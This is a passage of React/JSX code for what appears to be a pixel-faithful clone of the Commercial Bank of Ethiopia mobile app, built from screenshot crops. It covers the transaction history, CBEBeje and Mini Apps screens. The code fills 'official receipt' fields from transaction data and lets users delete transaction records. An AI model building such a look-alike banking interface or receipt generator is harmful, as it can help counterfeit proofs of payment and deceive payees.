                      setPhoneReceiverName(targetTx.receiverName || '');
                      setPhoneSendAmount(amt);
                    } else {
                      setTransferSource('cbe_account');
                    }

                    if (targetTx.serviceCharge && parseFloat(String(targetTx.serviceCharge)) > 0) {
                      setTransactionServiceCharge(parseFloat(String(targetTx.serviceCharge)) || 0);
                      setTransactionVat(parseFloat(String(targetTx.vat)) || 0);
                      setTransactionTotalCharges(parseFloat(String(targetTx.totalCharges)) || 0);
                      setTransactionTotalDeductions(parseFloat(String(targetTx.totalPaidAmount)) || 0);
                    } else if (targetTx.bank || targetTx.title?.includes('Wallet')) {
                      const calc = calculateTransferFees(parseFloat(amt) || 10);
                      setTransactionServiceCharge(calc.serviceCharge);
                      setTransactionVat(calc.taxAmount);
                      setTransactionTotalCharges(calc.totalCharges);
                      setTransactionTotalDeductions(calc.totalDeductions);
                    } else {
                      setTransactionServiceCharge(0);
                      setTransactionVat(0);
                      setTransactionTotalCharges(0);
                      setTransactionTotalDeductions(0);
                    }
                  }

                  setOfficialReceiptBackStep(10);
                  void openOfficialReceiptDirectlyInBrowser(targetTx);
                }}
                className="absolute bottom-[calc(4.5*var(--cbe-u))] right-[calc(4.5*var(--cbe-u))] w-[calc(22*var(--cbe-u))] h-[calc(22*var(--cbe-u))] bg-[#7a1c7d] hover:bg-[#68146a] active:scale-95 text-white rounded-[calc(4*var(--cbe-u))] shadow-2xl flex flex-col items-center justify-center space-y-[calc(1*var(--cbe-u))] cursor-pointer z-40 transition-all border border-purple-300/30"
                aria-label="Get Receipt"
              >
                <Receipt style={{ width: 'calc(7 * var(--cbe-u))', height: 'calc(7 * var(--cbe-u))' }} className="text-white" strokeWidth={2.2} />
                <span className="text-[length:calc(2.45*var(--cbe-u))] font-bold text-white tracking-wide">
                  Get Receipt
                </span>
              </button>
            </motion.div>
          )}

          {/* STEP 11: RECENT TRANSACTIONS SCREEN (Transaction history Page .png) */}
          {currentStep === 11 && (
            <motion.div
              key="step-11-recent-transactions"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#f3edf7] flex flex-col overflow-hidden select-none"
            >
              {/* 1. TOP APP BAR & TABS: Authentic crop from Transaction history Page .png */}
              <div className="relative w-full shrink-0 shadow-sm z-30 select-none">
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img
                  src="/screens/recent_tx_header_tabs.png"
                  alt="Recent Transactions Header and Tabs"
                  className="w-full h-auto block pointer-events-none select-none"
                  draggable={false}
                />

                {/* Hotspot: Top Left Purple Back Arrow Button -> Back to Transaction Detail Menu (Step 18) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(18)}
                  style={{
                    position: 'absolute',
                    top: '8.0%',
                    left: '3.5%',
                    width: '18.0%',
                    height: '42.0%',
                  }}
                  aria-label="Back to Transaction Detail"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-40 rounded-xl"
                />

                {/* Hotspot: Top Header Language Switcher (EN / አማ -> Opens Change Language Screen) */}
                <button
                  type="button"
                  onClick={openChangeLanguageScreen}
                  style={{
                    position: 'absolute',
                    top: '12.0%',
                    left: '87.5%',
                    width: '10.5%',
                    height: '38.0%',
                  }}
                  aria-label="Change Language"
                  title="Change Language / ቋንቋ ይምረጡ"
                  className={`cursor-pointer border-0 outline-none active:opacity-60 transition-opacity z-40 rounded-lg flex items-center justify-center ${
                    appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                  }`}
                >
                  {appLang === 'am' && (
                    <span
                      style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                      className="text-white leading-none font-sans"
                    >
                      {CBE_UI_TEXT.langBadge[appLang]}
                    </span>
                  )}
                </button>
                

                {/* Filter Tabs Hotspots & Active Indicators */}
                <div
                  style={{
                    position: 'absolute',
                    bottom: '0%',
                    left: '0%',
                    width: '100%',
                    height: '45.0%',
                  }}
                  className="grid grid-cols-4 z-40"
                >
                  <button
                    type="button"
                    onClick={() => setActiveTxTab('all')}
                    className="relative cursor-pointer bg-transparent border-0 outline-none flex items-center justify-center"
                    aria-label="All"
                  >
                    {activeTxTab === 'all' && (
                      <span className="absolute bottom-1 w-2.5 h-1 bg-white rounded-full shadow-xs" />
                    )}
                  </button>
                  <button
                    type="button"
                    onClick={() => setActiveTxTab('credit')}
                    className="relative cursor-pointer bg-transparent border-0 outline-none flex items-center justify-center"
                    aria-label="Credit"
                  >
                    {activeTxTab === 'credit' && (
                      <span className="absolute bottom-1 w-2.5 h-1 bg-white rounded-full shadow-xs" />
                    )}
                  </button>
                  <button
                    type="button"
                    onClick={() => setActiveTxTab('debit')}
                    className="relative cursor-pointer bg-transparent border-0 outline-none flex items-center justify-center"
                    aria-label="Debit"
                  >
                    {activeTxTab === 'debit' && (
                      <span className="absolute bottom-1 w-2.5 h-1 bg-white rounded-full shadow-xs" />
                    )}
                  </button>
                  <button
                    type="button"
                    onClick={() => setActiveTxTab('completed')}
                    className="relative cursor-pointer bg-transparent border-0 outline-none flex items-center justify-center"
                    aria-label="Completed"
                  >
                    {activeTxTab === 'completed' && (
                      <span className="absolute bottom-1 w-2.5 h-1 bg-white rounded-full shadow-xs" />
                    )}
                  </button>
                </div>
              </div>

              {/* 2. SCROLLABLE TRANSACTIONS LIST: Smooth native touch-pan-y scroll */}
              <div
                className="flex-1 w-full overflow-y-auto overflow-x-hidden p-3.5 space-y-2.5 bg-[#f3edf7] touch-pan-y"
                style={{
                  scrollbarWidth: 'none',
                  msOverflowStyle: 'none',
                  WebkitOverflowScrolling: 'touch',
                }}
              >
                {transactions
                  .filter((tx) => {
                    if (activeTxTab === 'all') return true;
                    if (activeTxTab === 'credit') return tx.type === 'credit';
                    if (activeTxTab === 'debit') return tx.type === 'debit';
                    if (activeTxTab === 'completed') return true;
                    return true;
                  })
                  .map((tx, idx) => (
                    <motion.div
                      key={`${tx.id}-${idx}`}
                      layout
                      initial={{ opacity: 0, y: 8 }}
                      animate={{ opacity: 1, y: 0 }}
                      exit={{ opacity: 0, scale: 0.95 }}
                      onPointerDown={(e) => startTxLongPress(tx, e)}
                      onPointerMove={handleTxPointerMove}
                      onPointerUp={() => endTxLongPress(tx)}
                      onPointerCancel={cancelTxLongPress}
                      onPointerLeave={cancelTxLongPress}
                      className="w-full bg-white rounded-2xl p-3 sm:p-3.5 shadow-[0_2px_10px_rgba(0,0,0,0.03)] border border-gray-100 flex items-center justify-between transition-all select-none cursor-pointer active:scale-[0.99] touch-pan-y"
                    >
                      {/* Left side: Circular arrow icon (Green downward arrow for credit/receive, red upward arrow for debit/send) and info */}
                      <div className="flex items-center space-x-2.5 min-w-0 pr-2">
                        {/* eslint-disable-next-line @next/next/no-img-element */}
                          <img
                            src={
                              tx.type === 'credit' || tx.title.toLowerCase().includes('receive')
                                ? '/screens/tx_arrow_down_green_icon.png'
                                : '/screens/tx_arrow_up_icon.png'
                            }
                            alt={tx.type === 'credit' || tx.title.toLowerCase().includes('receive') ? 'Receive Money' : 'Transfer'}
                            className="w-[calc(8.5*var(--cbe-u))] h-[calc(8.5*var(--cbe-u))] object-contain shrink-0 pointer-events-none select-none"
                            draggable={false}
                          />
                          <div className="min-w-0">
                            {/* Compact text size matching Screenshot_20261029-185406.png */}
                            <p className="font-bold text-[#1f2937] text-[length:calc(2.65*var(--cbe-u))] leading-tight truncate">
                              {tx.title}
                            </p>
                            <p className="text-[#9ca3af] text-[length:calc(2.25*var(--cbe-u))] font-mono mt-0.5">
                              {tx.date}
                            </p>
                          </div>
                        </div>

                        {/* Right side: Amount and purple Chevron */}
                        <div className="flex items-center space-x-2 shrink-0">
                          <span className="font-bold text-[#7a1c7d] text-[length:calc(3.1*var(--cbe-u))]">
                            {tx.amount}
                          </span>
                          <ChevronRight className="w-4 h-4 text-[#7a1c7d] shrink-0" strokeWidth={2.4} />
                        </div>
                      </motion.div>
                    ))}

                  {transactions.length === 0 && (
                    <div className="w-full py-12 text-center text-gray-500 text-[length:calc(2.6*var(--cbe-u))] font-medium">
                      ምንም የዝውውር ታሪክ የለም (No transactions found)
                    </div>
                  )}

                {/* Bottom spacer for clean comfortable scrolling, delete hint removed per request */}
                <div className="w-full h-8" />
              </div>

              {/* DELETE TRANSACTION CONFIRMATION MODAL (Opened via Long-press on any transaction) */}
              <AnimatePresence>
                {deleteModalTx && (
                  <motion.div
                    initial={{ opacity: 0 }}
                    animate={{ opacity: 1 }}
                    exit={{ opacity: 0 }}
                    className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-4 select-none"
                  >
                    <motion.div
                      initial={{ scale: 0.94, opacity: 0 }}
                      animate={{ scale: 1, opacity: 1 }}
                      exit={{ scale: 0.94, opacity: 0 }}
                      className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col p-4 space-y-3.5"
                    >
                      <div className="flex items-center space-x-2.5 text-red-600">
                        <div className="p-2 bg-red-100 rounded-full">
                          <Trash2 className="w-5 h-5 text-red-600" />
                        </div>
                        <div>
                          <h3 className="font-bold text-sm text-gray-800">
                            የዝውውር ታሪክ ሰርዝ
                          </h3>
                          <p className="text-[11px] text-gray-500">
                            Delete Transaction Record
                          </p>
                        </div>
                      </div>

                      <div className="bg-gray-50 rounded-xl p-3 border border-gray-100 text-xs space-y-1">
                        <p className="font-bold text-gray-800">
                          {deleteModalTx.title}
                        </p>
                        <p className="text-gray-600">
                          መጠን (Amount):{' '}
                          <span className="font-bold text-[#7a1c7d]">
                            {deleteModalTx.amount} ETB
                          </span>
                        </p>
                        <p className="text-gray-400 font-mono text-[10.5px]">
                          {deleteModalTx.date}
                        </p>
                      </div>

                      <p className="text-xs text-gray-600 leading-relaxed">
                        ይህን የዝውውር ታሪክ መሰረዝ ይፈልጋሉ?
                      </p>

                      <div className="flex items-center space-x-2 pt-1">
                        <button
                          type="button"
                          onClick={() => setDeleteModalTx(null)}
                          className="flex-1 py-2 px-3 bg-gray-100 hover:bg-gray-200 text-gray-700 font-semibold rounded-xl text-xs transition-colors cursor-pointer"
                        >
                          ተመለስ (Cancel)
                        </button>
                        <button
                          type="button"
                          onClick={handleDeleteTransaction}
                          className="flex-1 py-2 px-3 bg-red-600 hover:bg-red-700 text-white font-bold rounded-xl text-xs shadow-sm transition-colors cursor-pointer"
                        >
                          ሰርዝ (Delete)
                        </button>
                      </div>
                    </motion.div>
                  </motion.div>
                )}
              </AnimatePresence>
            </motion.div>
          )}

          {/* STEP 12: CBEBEJE SCREEN (Matching cbe beje .png) */}
          {currentStep === 12 && (
            <motion.div
              key="step-12-cbebeje"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#e0e0e0] flex flex-col overflow-hidden select-none"
            >
              <div
                className="w-full h-full overflow-y-auto overflow-x-hidden bg-[#e0e0e0]"
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col justify-between bg-[#e0e0e0]">
                  <PngSlice
                    src="/screens/clean/cbe_beje_notext.png"
                    alt="CBEBeje Screen"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={0}
                    sliceHeight={1068}
                  >
                    {/* Crisp Header Title: CBEBeje / ሲቢኢበጄ */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(3.45, 1527, 0, 1068),
                        left: '20.0%',
                        width: '60.0%',
                        height: sliceHeightPct(2.5, 1527, 1068),
                      }}
                      className="pointer-events-none select-none flex items-center justify-center z-10"
                    >
                      <span
                        style={{ fontSize: 'calc(2.8 * var(--cbe-u))', fontWeight: 700 }}
                        className="text-white leading-none whitespace-nowrap font-sans tracking-wide"
                      >
                        {CBE_UI_TEXT.cbebeje.headerTitle[appLang]}
                      </span>
                    </div>

                    {/* Top Bar: Search Icon */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(appLang === 'am' ? 'ፈልግ (Search CBEBeje)' : 'Search CBEBeje');
                        setTimeout(() => setReceiptToast(''), 2000);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(2.4, 1527, 0, 1068),
                        right: '13.5%',
                        width: '9.0%',
                        height: sliceHeightPct(4.2, 1527, 1068),
                      }}
                      aria-label="Search"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full"
                    />

                    {/* Top Bar: Interactive Language Toggle (EN / አማ) */}
                    <button
                      type="button"
                      onClick={toggleAppLang}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(2.95, 1527, 0, 1068),
                        right: '1.8%',
                        width: '7.5%',
                        height: sliceHeightPct(3.6, 1527, 1068),
                      }}
                      aria-label="Change Language"
                      title="Change Language / ቋንቋ ይምረጡ"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-30 rounded-lg flex items-center justify-center"
                    >
                      <span
                        style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                        className="text-white leading-none whitespace-nowrap font-sans"
                      >
                        {CBE_UI_TEXT.langBadge[appLang]}
                      </span>
                    </button>

                    {/* Crisp Sub-Tab Labels: Ordinary / Overdraft */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(31.75, 1527, 0, 1068),
                        left: '33.4%',
                        width: '16.0%',
                      }}
                      className="pointer-events-none select-none flex justify-center z-10"
                    >
                      <span
                        style={{
                          fontSize: appLang === 'am' ? 'calc(1.95 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))',
                          fontWeight: 700,
                          color: cbeBejeTab === 'ordinary' ? '#822284' : '#a8a8a8',
                        }}
                        className="leading-none whitespace-nowrap font-sans"
                      >
                        {CBE_UI_TEXT.cbebeje.ordinaryTab[appLang]}
                      </span>
                    </div>

                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(31.75, 1527, 0, 1068),
                        left: '50.5%',
                        width: '16.0%',
                      }}
                      className="pointer-events-none select-none flex justify-center z-10"
                    >
                      <span
                        style={{
                          fontSize: appLang === 'am' ? 'calc(1.95 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))',
                          fontWeight: 700,
                          color: cbeBejeTab === 'overdraft' ? '#822284' : '#a8a8a8',
                        }}
                        className="leading-none whitespace-nowrap font-sans"
                      >
                        {CBE_UI_TEXT.cbebeje.overdraftTab[appLang]}
                      </span>
                    </div>

                    {/* Crisp Service Card Titles & Descriptions */}
                    {CBE_UI_TEXT.cbebeje.cards.map((card) => (
                      <div
                        key={card.id}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(card.topPct, 1527, 0, 1068),
                          left: '23.8%',
                          width: '62.0%',
                        }}
                        className="pointer-events-none select-none flex flex-col gap-[calc(0.65*var(--cbe-u))] z-10"
                      >
                        <span
                          style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 700, color: '#1f1f1f' }}
                          className="leading-tight whitespace-nowrap font-sans"
                        >
                          {card.title[appLang]}
                        </span>
                        <span
                          style={{
                            fontSize: appLang === 'am' ? 'calc(1.95 * var(--cbe-u))' : 'calc(2.02 * var(--cbe-u))',
                            fontWeight: 400,
                            color: '#555555',
                          }}
                          className="leading-[1.3] font-sans"
                        >
                          {card.description[appLang]}
                        </span>
                      </div>
                    ))}

                    {/* Ordinary Tab Hotspot */}
                    <button
                      type="button"
                      onClick={() => {
                        setCbeBejeTab('ordinary');
                        setReceiptToast(appLang === 'am' ? 'መደበኛ የቁጠባ ሂሳብ' : 'Ordinary Savings Account');
                        setTimeout(() => setReceiptToast(''), 2000);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(24.2, 1527, 0, 1068),
                        left: '34.0%',
                        width: '15.0%',
                        height: sliceHeightPct(9.5, 1527, 1068),
                      }}
                      aria-label="Ordinary Tab"
                      className="cursor-pointer bg-transparent border-0 outline-none active:scale-95 transition-transform z-20 rounded-full"
                    />

                    {/* Overdraft Tab Hotspot */}
                    <button
                      type="button"
                      onClick={() => {
                        setCbeBejeTab('overdraft');
                        setReceiptToast(
                          appLang === 'am'
                            ? 'የኦቨርድራፍት አገልግሎት - ንቁ ብድር የለም'
                            : 'Overdraft Credit Service - No Active Overdraft'
                        );
                        setTimeout(() => setReceiptToast(''), 2200);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(24.2, 1527, 0, 1068),
                        left: '51.5%',
                        width: '15.0%',
                        height: sliceHeightPct(9.5, 1527, 1068),
                      }}
                      aria-label="Overdraft Tab"
                      className="cursor-pointer bg-transparent border-0 outline-none active:scale-95 transition-transform z-20 rounded-full"
                    />

                    {/* Card 1: Micro Saving */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(
                          appLang === 'am'
                            ? 'ማይክሮ ቁጠባ: 7% የወለድ ተመን'
                            : 'Micro Saving: 7% Annual Interest'
                        );
                        setTimeout(() => setReceiptToast(''), 2500);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(39.0, 1527, 0, 1068),
                        left: '3.0%',
                        width: '94.0%',
                        height: sliceHeightPct(8.8, 1527, 1068),
                      }}
                      aria-label="Micro Saving"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 active:scale-[0.99] transition-all z-20 rounded-2xl"
                    />

                    {/* Card 2: Micro Loan */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(
                          appLang === 'am'
                            ? 'ማይክሮ ብድር: ማይክሮ ብድር በቀላሉ ያግኙ'
                            : 'Micro Loan: Assistance to Process Micro Loan Easily'
                        );
                        setTimeout(() => setReceiptToast(''), 2500);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(49.4, 1527, 0, 1068),
                        left: '3.0%',
                        width: '94.0%',
                        height: sliceHeightPct(8.8, 1527, 1068),
                      }}
                      aria-label="Micro Loan"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 active:scale-[0.99] transition-all z-20 rounded-2xl"
                    />

                    {/* Card 3: Fixed Saving */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(
                          appLang === 'am'
                            ? 'ቋሚ ቁጠባ: 8%+ የወለድ ተመን በሲቢኢ ብር'
                            : 'Fixed Saving: Earn 8%+ Interest with CBEBirr'
                        );
                        setTimeout(() => setReceiptToast(''), 2500);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(59.8, 1527, 0, 1068),
                        left: '3.0%',
                        width: '94.0%',
                        height: sliceHeightPct(8.8, 1527, 1068),
                      }}
                      aria-label="Fixed Saving"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 active:scale-[0.99] transition-all z-20 rounded-2xl"
                    />
                  </PngSlice>

                  <div className="flex-1 min-h-0 w-full bg-[#e0e0e0]" />

                  <PngSlice
                    src="/screens/clean/cbe_beje_notext.png"
                    alt="CBEBeje Bottom Navigation"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={1335}
                    sliceHeight={192}
                  >
                    {/* Crisp Bottom Nav Labels (Inactive Tabs; center CBEBeje has raised logo) */}
                    {[
                      { label: CBE_UI_TEXT.nav.home[appLang], left: '0%' },
                      { label: CBE_UI_TEXT.nav.pay[appLang], left: '20%' },
                      { label: CBE_UI_TEXT.nav.miniApps[appLang], left: '60%' },
                      { label: CBE_UI_TEXT.nav.others[appLang], left: '80%' },
                    ].map((tab) => (
                      <div
                        key={tab.left}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(96.65, 1527, 1335, 192),
                          left: tab.left,
                          width: '20%',
                        }}
                        className="pointer-events-none select-none flex justify-center z-20"
                      >
                        <span
                          style={{ fontSize: appLang === 'am' ? 'calc(1.90 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))', fontWeight: 400 }}
                          className="text-white leading-none whitespace-nowrap font-sans"
                        >
                          {tab.label}
                        </span>
                      </div>
                    ))}

                    {/* Bottom Navigation Bar Hotspots */}
                    {/* Tab 1: Home */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(4)}
                      style={{
                        position: 'absolute',
                        bottom: '0%',
                        left: '0.0%',
                        width: '20.0%',
                        height: sliceHeightPct(11.0, 1527, 192),
                      }}
                      aria-label="Go to Home"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                    />

                    {/* Tab 2: Pay */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(14)}
                      style={{
                        position: 'absolute',
                        bottom: '0%',
                        left: '20.0%',
                        width: '20.0%',
                        height: sliceHeightPct(11.0, 1527, 192),
                      }}
                      aria-label="Go to Pay Page"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                    />

                    {/* Tab 3: CBEBeje (Center Active) */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(appLang === 'am' ? 'ሲቢኢበጄ' : 'CBEBeje Active');
                        setTimeout(() => setReceiptToast(''), 1500);
                      }}
                      style={{
                        position: 'absolute',
                        bottom: '0%',
                        left: '40.0%',
                        width: '20.0%',
                        height: sliceHeightPct(12.5, 1527, 192),
                      }}
                      aria-label="CBEBeje Active Tab"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                    />

                    {/* Tab 4: Mini Apps */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(13)}
                      style={{
                        position: 'absolute',
                        bottom: '0%',
                        left: '60.0%',
                        width: '20.0%',
                        height: sliceHeightPct(11.0, 1527, 192),
                      }}
                      aria-label="Go to Mini Apps"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                    />

                    {/* Tab 5: Others */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(5)}
                      style={{
                        position: 'absolute',
                        bottom: '0%',
                        left: '80.0%',
                        width: '20.0%',
                        height: sliceHeightPct(11.0, 1527, 192),
                      }}
                      aria-label="Go to Others Page"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                    />
                  </PngSlice>
                </div>
              </div>

              {/* Action Toast Feedback */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 13: MINI APPS SCREEN (Matching mini apps .png) */}
          {currentStep === 13 && (
            <motion.div
              key="step-13-mini-apps"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#e0e0e0] flex flex-col overflow-hidden select-none"
            >
              {/* 1. FIXED TOP HEADER */}
              <PngSlice
                src="/screens/clean/mini_apps_notext.png"
                alt="Mini Apps Header"
                naturalWidth={720}
                naturalHeight={1527}
                sliceY={0}
                sliceHeight={105}
                className="shrink-0 z-20"
              >
                {/* Crisp Header Title: Mini Apps / ሚኒ አፕስ */}
                <div
                  style={{
                    position: 'absolute',
                    top: sliceTopPct(2.25, 1527, 0, 105),
                    left: '20.0%',
                    width: '60.0%',
                    height: sliceHeightPct(2.4, 1527, 105),
                  }}
                  className="pointer-events-none select-none flex items-center justify-center z-10"
                >
                  <span
                    style={{ fontSize: 'calc(2.8 * var(--cbe-u))', fontWeight: 700 }}
                    className="text-white leading-none whitespace-nowrap font-sans tracking-wide"
                  >
                    {CBE_UI_TEXT.miniApps.headerTitle[appLang]}
                  </span>
                </div>

                {/* Top Bar: Search Icon */}
                <button
                  type="button"
                  onClick={() => {
                    setReceiptToast(appLang === 'am' ? 'ፈልግ (Search Mini Apps)' : 'Search Mini Apps');
                    setTimeout(() => setReceiptToast(''), 2000);
                  }}
                  style={{
                    position: 'absolute',
                    top: sliceTopPct(1.8, 1527, 0, 105),
                    right: '13.5%',
                    width: '9.0%',
                    height: sliceHeightPct(3.6, 1527, 105),
                  }}
                  aria-label="Search"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full"
                />

                {/* Top Bar: Interactive Language Toggle (EN / አማ) */}
                <button
                  type="button"
                  onClick={toggleAppLang}
                  style={{
                    position: 'absolute',
                    top: sliceTopPct(1.8, 1527, 0, 105),
                    right: '1.8%',
                    width: '7.5%',
                    height: sliceHeightPct(3.4, 1527, 105),
                  }}
                  aria-label="Language Toggle"
                  title="Change Language / ቋንቋ ይምረጡ"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30 rounded-lg flex items-center justify-center"
                >
                  <span
                    style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                    className="text-white leading-none whitespace-nowrap font-sans"
                  >
                    {CBE_UI_TEXT.langBadge[appLang]}
                  </span>
                </button>
              </PngSlice>

              {/* 2. SCROLLABLE MIDDLE GRID */}
              <div
                className="flex-1 min-h-0 w-full overflow-y-auto overflow-x-hidden bg-[#e0e0e0] touch-pan-y"
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none', WebkitOverflowScrolling: 'touch' }}
              >
                <PngSlice
                  src="/screens/clean/mini_apps_notext.png"
                  alt="Mini Apps Grid"
                  naturalWidth={720}
                  naturalHeight={1527}
                  sliceY={105}
                  sliceHeight={1180}
                >
                  {/* Crisp Labels for all 20 Mini App Cards */}
                  {CBE_UI_TEXT.miniApps.items.map((item) => (
                    <div
                      key={`label-${item.id}`}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(item.textTopPct, 1527, 105, 1180),
                        left: item.cardLeft,
                        width: '29.2%',
                      }}
                      className="pointer-events-none select-none flex justify-center px-[calc(0.8*var(--cbe-u))] z-10"
                    >
                      <span
                        style={{
                          fontSize: appLang === 'am' ? 'calc(1.85 * var(--cbe-u))' : 'calc(1.98 * var(--cbe-u))',
                          fontWeight: 400,
                          color: '#3f3f3f',
                        }}
                        className="leading-tight text-center whitespace-nowrap overflow-hidden text-ellipsis max-w-full font-sans"
                      >
                        {item.label[appLang]}
                      </span>
                    </div>
                  ))}

                  {/* 20 Interactive Mini App Card Hotspots */}
                  {CBE_UI_TEXT.miniApps.items.map((item) => (
                    <button
                      key={item.id}
                      type="button"
                      onClick={() => {
                        setReceiptToast(
                          appLang === 'am'
                            ? `${item.label.am} እየተከፈተ ነው...`
                            : `Opening ${item.enName}...`
                        );
                        setTimeout(() => setReceiptToast(''), 2200);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(parseFloat(item.cardTop), 1527, 105, 1180),
                        left: item.cardLeft,
                        width: '29.2%',
                        height: sliceHeightPct(9.4, 1527, 1180),
                      }}
                      aria-label={item.enName}
                      className="cursor-pointer bg-transparent border-0 outline-none active:scale-95 transition-transform rounded-2xl z-20"
                    />
                  ))}
                </PngSlice>
              </div>

              {/* 3. FIXED BOTTOM NAVIGATION BAR */}
              <PngSlice
                src="/screens/clean/mini_apps_notext.png"
                alt="Mini Apps Bottom Navigation"
                naturalWidth={720}
                naturalHeight={1527}
                sliceY={1336}
                sliceHeight={191}
                className="shrink-0 z-20"
              >
                {/* Crisp Bottom Nav Labels (Inactive Tabs; Mini Apps is active raised icon) */}
                {[
                  { label: CBE_UI_TEXT.nav.home[appLang], left: '0%' },
                  { label: CBE_UI_TEXT.nav.pay[appLang], left: '20%' },
                  { label: CBE_UI_TEXT.nav.cbebeje[appLang], left: '40%' },
                  { label: CBE_UI_TEXT.nav.others[appLang], left: '80%' },
                ].map((tab) => (
                  <div
                    key={tab.left}
                    style={{
                      position: 'absolute',
                      top: sliceTopPct(96.65, 1527, 1336, 191),
                      left: tab.left,
                      width: '20%',
                    }}
                    className="pointer-events-none select-none flex justify-center z-20"
                  >
                    <span
                      style={{ fontSize: appLang === 'am' ? 'calc(1.90 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))', fontWeight: 400 }}
                      className="text-white leading-none whitespace-nowrap font-sans"
                    >
                      {tab.label}
                    </span>
                  </div>
                ))}

                {/* Bottom Navigation Bar */}
                {/* Tab 1: Home */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(4)}
                  style={{
                    position: 'absolute',
                    bottom: '0%',
                    left: '0.0%',
                    width: '20.0%',
                    height: sliceHeightPct(11.0, 1527, 191),
                  }}
                  aria-label="Go to Home"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Tab 2: Pay */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(14)}
                  style={{
                    position: 'absolute',
                    bottom: '0%',
                    left: '20.0%',
                    width: '20.0%',
                    height: sliceHeightPct(11.0, 1527, 191),
                  }}
                  aria-label="Go to Pay Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Tab 3: CBEBeje */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(12)}
                  style={{
                    position: 'absolute',
                    bottom: '0%',
                    left: '40.0%',
                    width: '20.0%',
                    height: sliceHeightPct(11.0, 1527, 191),
                  }}
                  aria-label="Go to CBEBeje"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Tab 4: Mini Apps (Active Raised Button) */}
                <button
                  type="button"
                  onClick={() => {
                    setReceiptToast(appLang === 'am' ? 'ሚኒ አፕስ' : 'Mini Apps Active');
                    setTimeout(() => setReceiptToast(''), 1500);
                  }}
                  style={{
                    position: 'absolute',
                    bottom: '0%',
